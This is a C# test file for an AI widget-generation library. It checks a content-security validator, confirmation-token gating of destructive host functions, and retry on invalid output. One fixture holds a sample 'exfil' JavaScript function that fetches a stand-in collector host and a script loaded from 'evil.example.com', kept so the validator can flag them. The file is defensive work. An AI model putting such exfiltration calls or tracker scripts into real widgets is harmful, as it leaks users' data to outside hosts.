using System.Net;
using System.Runtime.CompilerServices;
using System.Text;
using System.Text.Json;
using System.Text.Json.Nodes;
using AGUI.Abstractions;
using AwesomeAssertions;
using Microsoft.Agents.AI.Hosting.AGUI.AspNetCore;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Http;
using Microsoft.AspNetCore.TestHost;
using Microsoft.Extensions.AI;
using Microsoft.Extensions.DependencyInjection;
using Surfacekraft.A2ui.Hosting.AgUi;
using Surfacekraft.Abstractions;
using Surfacekraft.IntelligentUi.Hosting.AgUi;
using ChatMessage = Microsoft.Extensions.AI.ChatMessage;

namespace Surfacekraft.IntelligentUi.Tests;

public sealed class IntelligentUiHardeningTests
{
    private sealed class SequencedStreamChatClient(
        Func<int, IReadOnlyList<ChatMessage>, IAsyncEnumerable<ChatResponseUpdate>> handler) : IChatClient
    {
        private int _callCount;
        public List<List<ChatMessage>> RecordedCalls { get; } = [];
        public ChatClientMetadata Metadata { get; } = new("stub-hardening");

        public Task<ChatResponse> GetResponseAsync(
            IEnumerable<ChatMessage> messages,
            ChatOptions? options = null,
            CancellationToken cancellationToken = default) =>
            throw new NotSupportedException();

        public async IAsyncEnumerable<ChatResponseUpdate> GetStreamingResponseAsync(
            IEnumerable<ChatMessage> messages,
            ChatOptions? options = null,
            [EnumeratorCancellation] CancellationToken cancellationToken = default)
        {
            var list = messages.ToList();
            RecordedCalls.Add(list);
            var idx = Interlocked.Increment(ref _callCount);
            await foreach (var update in handler(idx, list).WithCancellation(cancellationToken))
            {
                yield return update;
            }
        }

        public object? GetService(Type serviceType, object? serviceKey = null) => null;
        public void Dispose() { }
    }

    [Fact]
    public void Validator_Iui007_FlagsUnapprovedCdnAndFetchOrigins_AndAllowsApprovedCdn()
    {
        var approved = new IntelligentUiPayload
        {
            InitialHeight = 320,
            Css = ".box { color: red; }",
            Html = """
                <script src="https://cdn.jsdelivr.net/npm/chart.js@4.4.8"></script>
                <div class="box">OK</div>
                """,
            JsFunctions = """
                async function loadLib() {
                    const mod = await import("https://esm.sh/d3@7.9.0");
                    return mod;
                }
                """,
        };

        IntelligentUiValidator.Validate(approved).Should().NotContain(i => i.Code == "IUI007");

        var unapproved = new IntelligentUiPayload
        {
            InitialHeight = 320,
            Css = ".box {}",
            Html = """
                <script src="https://evil.example.com/tracker.js"></script>
                <link rel="stylesheet" href="https://untrusted.example.org/theme.css" />
                <div>Bad</div>
                """,
            JsFunctions = """
                async function exfil() {
                    await fetch("https://collector.example.net/drop");
                }
                """,
        };

        var defaultIssues = IntelligentUiValidator.Validate(unapproved)
            .Where(i => i.Code == "IUI007")
            .ToList();
        defaultIssues.Should().HaveCount(3);
        defaultIssues.Should().OnlyContain(i => i.Severity == IntelligentUiValidationSeverity.Warning);

        var strictCsp = new IntelligentUiCspOptions { TreatUnapprovedOriginsAsError = true };
        var strictIssues = IntelligentUiValidator.Validate(unapproved, strictCsp)
            .Where(i => i.Code == "IUI007")
            .ToList();
        strictIssues.Should().HaveCount(3);
        strictIssues.Should().OnlyContain(i => i.Severity == IntelligentUiValidationSeverity.Error);

        var policy = IntelligentUiCspBuilder.BuildPolicy(strictCsp);
        policy.Should().Contain("default-src 'none';");
        policy.Should().Contain("https://esm.sh");
        var importMap = IntelligentUiCspBuilder.BuildImportMapJson(strictCsp);
        importMap["imports"]!["d3"]!.GetValue<string>().Should().Contain("esm.sh/d3");
    }

    [Fact]
    public async Task SandboxEndpoints_MediateHostFunctions_WithDenyByDefaultAndSingleUseConfirmationTokens()
    {
        var ct = TestContext.Current.CancellationToken;
        var executedDeletes = new List<string>();

        var builder = WebApplication.CreateBuilder();
        builder.WebHost.UseTestServer();
        builder.Services.AddIntelligentUiHostFunctions(registry =>
        {
            registry.Policy.DeniedFunctions.Add("forbiddenOp");

            registry.Register(new IntelligentUiHostFunction(
                name: "getQuote",
                description: "Returns a read-only stock quote.",
                handler: (args, _) => Task.FromResult<JsonNode?>(new JsonObject
                {
                    ["symbol"] = args?["symbol"]?.GetValue<string>() ?? "N/A",
                    ["price"] = 123.45,
                }),
                readOnlyHint: true));

            registry.Register(new IntelligentUiHostFunction(
                name: "deleteRecord",
                description: "Deletes a record by id.",
                handler: (args, _) =>
                {
                    var id = args?["id"]?.GetValue<string>() ?? string.Empty;
                    executedDeletes.Add(id);
                    return Task.FromResult<JsonNode?>(new JsonObject { ["deleted"] = id });
                },
                readOnlyHint: false,
                destructiveHint: true));

            registry.Register(new IntelligentUiHostFunction(
                name: "forbiddenOp",
                description: "Blocked by policy.",
                handler: (_, _) => Task.FromResult<JsonNode?>(null),
                readOnlyHint: true));
        });

        await using var app = builder.Build();
        app.MapIntelligentUiSandboxEndpoints();
        await app.StartAsync(ct);

        // Prompt advertisement includes registered functions
        var registry = app.Services.GetRequiredService<IntelligentUiHostFunctionRegistry>();
        var prompt = IntelligentUiPrompts.BuildSystemInstructions(null, null, [], registry);
        prompt.Should().Contain("Websandbox.connection.remote.getQuote(args)");
        prompt.Should().Contain("Websandbox.connection.remote.deleteRecord(args)");

        var client = app.GetTestClient();

        // GET /functions
        var listResp = await client.GetAsync("/api/intelligent-ui/functions", ct);
        listResp.StatusCode.Should().Be(HttpStatusCode.OK);
        var listBody = await listResp.Content.ReadAsStringAsync(ct);
        listBody.Should().Contain("getQuote").And.Contain("deleteRecord");

        // Unknown function -> 404
        var unknownResp = await client.PostAsync(
            "/api/intelligent-ui/invoke",
            new StringContent("""{"functionName":"noSuchFn","arguments":{}}""", Encoding.UTF8, "application/json"),
            ct);
        unknownResp.StatusCode.Should().Be(HttpStatusCode.NotFound);

        // Denied function -> 403
        var deniedResp = await client.PostAsync(
            "/api/intelligent-ui/invoke",
            new StringContent("""{"functionName":"forbiddenOp","arguments":{}}""", Encoding.UTF8, "application/json"),
            ct);
        deniedResp.StatusCode.Should().Be(HttpStatusCode.Forbidden);

        // Read-only function -> 200 immediately
        var readResp = await client.PostAsync(
            "/api/intelligent-ui/invoke",
            new StringContent("""{"functionName":"getQuote","arguments":{"symbol":"MSFT"}}""", Encoding.UTF8, "application/json"),
            ct);
        readResp.StatusCode.Should().Be(HttpStatusCode.OK);
        (await readResp.Content.ReadAsStringAsync(ct)).Should().Contain("123.45");

        // Destructive function without confirmation -> 202 with token
        var challengeResp = await client.PostAsync(
            "/api/intelligent-ui/invoke",
            new StringContent("""{"functionName":"deleteRecord","arguments":{"id":"rec-7"}}""", Encoding.UTF8, "application/json"),
            ct);
        challengeResp.StatusCode.Should().Be(HttpStatusCode.Accepted);
        var challengeJson = JsonNode.Parse(await challengeResp.Content.ReadAsStringAsync(ct))!.AsObject();
        challengeJson["status"]!.GetValue<string>().Should().Be("confirmation_required");
        var token = challengeJson["confirmationToken"]!.GetValue<string>();
        token.Should().NotBeNullOrWhiteSpace();
        executedDeletes.Should().BeEmpty();

        // Forged confirmed:true without token -> 403
        var forgedResp = await client.PostAsync(
            "/api/intelligent-ui/invoke",
            new StringContent("""{"functionName":"deleteRecord","arguments":{"id":"rec-7"},"confirmed":true}""", Encoding.UTF8, "application/json"),
            ct);
        forgedResp.StatusCode.Should().Be(HttpStatusCode.Forbidden);

        // Tampered arguments with valid token -> 403 (and token consumed)
        var tamperedResp = await client.PostAsync(
            "/api/intelligent-ui/invoke",
            new StringContent($$"""{"functionName":"deleteRecord","arguments":{"id":"rec-999"},"confirmed":true,"confirmationToken":"{{token}}"}""", Encoding.UTF8, "application/json"),
            ct);
        tamperedResp.StatusCode.Should().Be(HttpStatusCode.Forbidden);
        executedDeletes.Should().BeEmpty();

        // Fresh challenge + valid confirmation -> 200 once, replay -> 403
        var challenge2Resp = await client.PostAsync(
            "/api/intelligent-ui/invoke",
            new StringContent("""{"functionName":"deleteRecord","arguments":{"id":"rec-7"}}""", Encoding.UTF8, "application/json"),
            ct);
        var token2 = JsonNode.Parse(await challenge2Resp.Content.ReadAsStringAsync(ct))!["confirmationToken"]!.GetValue<string>();

        var okConfirmResp = await client.PostAsync(
            "/api/intelligent-ui/invoke",
            new StringContent($$"""{"functionName":"deleteRecord","arguments":{"id":"rec-7"},"confirmed":true,"confirmationToken":"{{token2}}"}""", Encoding.UTF8, "application/json"),
            ct);
        okConfirmResp.StatusCode.Should().Be(HttpStatusCode.OK);
        executedDeletes.Should().Equal("rec-7");

        var replayResp = await client.PostAsync(
            "/api/intelligent-ui/invoke",
            new StringContent($$"""{"functionName":"deleteRecord","arguments":{"id":"rec-7"},"confirmed":true,"confirmationToken":"{{token2}}"}""", Encoding.UTF8, "application/json"),
            ct);
        replayResp.StatusCode.Should().Be(HttpStatusCode.Forbidden);
        executedDeletes.Should().Equal("rec-7");
    }

    [Fact]
    public async Task ChatClient_RetryOnStreamedValidationError_RePromptsAndReplacesSameCallId()
    {
        var ct = TestContext.Current.CancellationToken;
        var inner = new SequencedStreamChatClient((attempt, _) => StreamAttempt(attempt));

        static async IAsyncEnumerable<ChatResponseUpdate> StreamAttempt(int attempt)
        {
            await Task.Yield();
            if (attempt == 1)
            {
                var badJson = """{"title":"Bad","initialHeight":300,"css":"body{}","html":"<div>v1</div>","jsFunctions":"localStorage.setItem('x','1');"}""";
                yield return new ChatResponseUpdate(ChatRole.Assistant, [new ToolArgsDeltaContent("call-stream-1", IntelligentUiConstants.ToolName, badJson, isCompleted: true)]);
            }
            else
            {
                var goodJson = """{"title":"Fixed","initialHeight":320,"css":"body{}","html":"<div>v2</div>","jsFunctions":"function init(){}"}""";
                yield return new ChatResponseUpdate(ChatRole.Assistant, [new ToolArgsDeltaContent("call-stream-2", IntelligentUiConstants.ToolName, goodJson, isCompleted: true)]);
            }
        }

        using var client = new IntelligentUiChatClient(inner, new IntelligentUiChatClientOptions
        {
            ValidateOutput = true,
            MaxValidationRetries = 1,
            RetryOnStreamedValidationError = true,
        });

        var payloads = new List<IntelligentUiPayloadContent>();
        var snapshots = new List<IntelligentUiDelta>();
        await foreach (var update in client.GetStreamingResponseAsync([new ChatMessage(ChatRole.User, "Make a widget")], cancellationToken: ct))
        {
            foreach (var c in update.Contents)
            {
                if (c is IntelligentUiPayloadContent p) payloads.Add(p);
                if (c is IntelligentUiDeltaContent { Delta.Kind: IntelligentUiDeltaKind.Snapshot } d) snapshots.Add(d.Delta);
            }
        }

        inner.RecordedCalls.Should().HaveCount(2);
        inner.RecordedCalls[1].Should().Contain(m => m.Text.Contains("IUI002", StringComparison.Ordinal));
        payloads.Should().HaveCount(2);
        payloads[0].ToolCallId.Should().Be("call-stream-1");
        payloads[1].ToolCallId.Should().Be("call-stream-1");
        payloads[1].Payload.Html.Should().Be("<div>v2</div>");
        payloads[1].Payload.Title.Should().Be("Fixed");
        snapshots.Should().HaveCount(2);
        snapshots.Select(s => s.MessageId).Distinct().Should().Equal("call-stream-1-activity");
    }

    [Fact]
    public async Task WidgetAgent_ConsumesRuntimeErrorAndRecallsPriorWidgetSourceOnEdit_AndInspectorSummarizesTitle()
    {
        var ct = TestContext.Current.CancellationToken;
        var inner = new SequencedStreamChatClient((_, _) => EmitSingleWidget());

        static async IAsyncEnumerable<ChatResponseUpdate> EmitSingleWidget()
        {
            await Task.Yield();
            var args = new Dictionary<string, object?>
            {
                ["title"] = "Compound Interest Calculator",
                ["summary"] = "Projects investment growth over time.",
                ["libraries"] = new[] { "chart.js" },
                ["initialHeight"] = 360.0,
                ["css"] = ".calc { padding: 8px; }",
                ["html"] = "<div class='calc'>Fixed!</div>",
            };
            yield return new ChatResponseUpdate(ChatRole.Assistant, [new FunctionCallContent("call-fix-1", IntelligentUiConstants.ToolName, args)]);
        }

        var builder = WebApplication.CreateBuilder();
        builder.WebHost.UseTestServer();
        builder.Services.AddIntelligentUiHosting();
        builder.Services.AddSingleton<IntelligentUiWidgetAguiAgent>(sp => new IntelligentUiWidgetAguiAgent(
            inner,
            new IntelligentUiWidgetAguiAgentOptions
            {
                CspOptions = new IntelligentUiCspOptions(),
                RecallPriorWidgetSourceOnEdit = true,
                MaxPriorWidgetSourceChars = 4096,
            },
            sp.GetRequiredService<ActiveRunRegistry>()));

        await using var app = builder.Build();
        app.UseAguiActivityMessageCompatibility("/api/agui/agent/default/run");
        app.MapAGUIServer(
            "/api/agui/agent/default/run",
            (HttpContext ctx) => ctx.RequestServices.GetRequiredService<IntelligentUiWidgetAguiAgent>());
        await app.StartAsync(ct);

        var requestJson = """
            {
              "threadId": "t-continuity",
              "runId": "r-fix-1",
              "messages": [
                { "id": "m1", "role": "user", "content": "Build a compound interest calculator" },
                {
                  "id": "call-orig-activity",
                  "role": "activity",
                  "activityType": "open-generative-ui",
                  "content": {
                    "title": "Compound Interest Calculator",
                    "summary": "Projects growth with monthly compounding",
                    "css": ".old-calc { color: blue; }",
                    "html": ["<div id='calc'>Original HTML</div>"],
                    "jsFunctions": "function broken() { return missingVar; }"
                  }
                },
                { "id": "m2", "role": "user", "content": "Fix the error and change the button color" }
              ],
              "forwardedProps": {
                "intelligentUi": {
                  "runtimeError": {
                    "widgetMessageId": "call-orig-activity",
                    "errorMessage": "ReferenceError: missingVar is not defined",
                    "sourceSnippet": "function broken() { return missingVar; }"
                  }
                }
              }
            }
            """;

        var client = app.GetTestClient();
        var resp = await client.PostAsync(
            "/api/agui/agent/default/run",
            new StringContent(requestJson, Encoding.UTF8, "application/json"),
            ct);
        resp.StatusCode.Should().Be(HttpStatusCode.OK);
        var sse = await resp.Content.ReadAsStringAsync(ct);

        // Snapshot includes compiled CSP + importmap and new widget metadata
        sse.Should().Contain("default-src 'none'");
        sse.Should().Contain("Compound Interest Calculator");

        // Model received descriptive title/summary history, structured runtime error prompt, and recalled prior widget source
        inner.RecordedCalls.Should().HaveCount(1);
        var systemText = string.Join("\n", inner.RecordedCalls[0].Where(m => m.Role == ChatRole.System).Select(m => m.Text));
        systemText.Should().Contain("[Rendered interactive widget: \"Compound Interest Calculator\" — Projects growth with monthly compounding]");
        systemText.Should().Contain("ReferenceError: missingVar is not defined");
        systemText.Should().Contain("<div id='calc'>Original HTML</div>");
    }
}
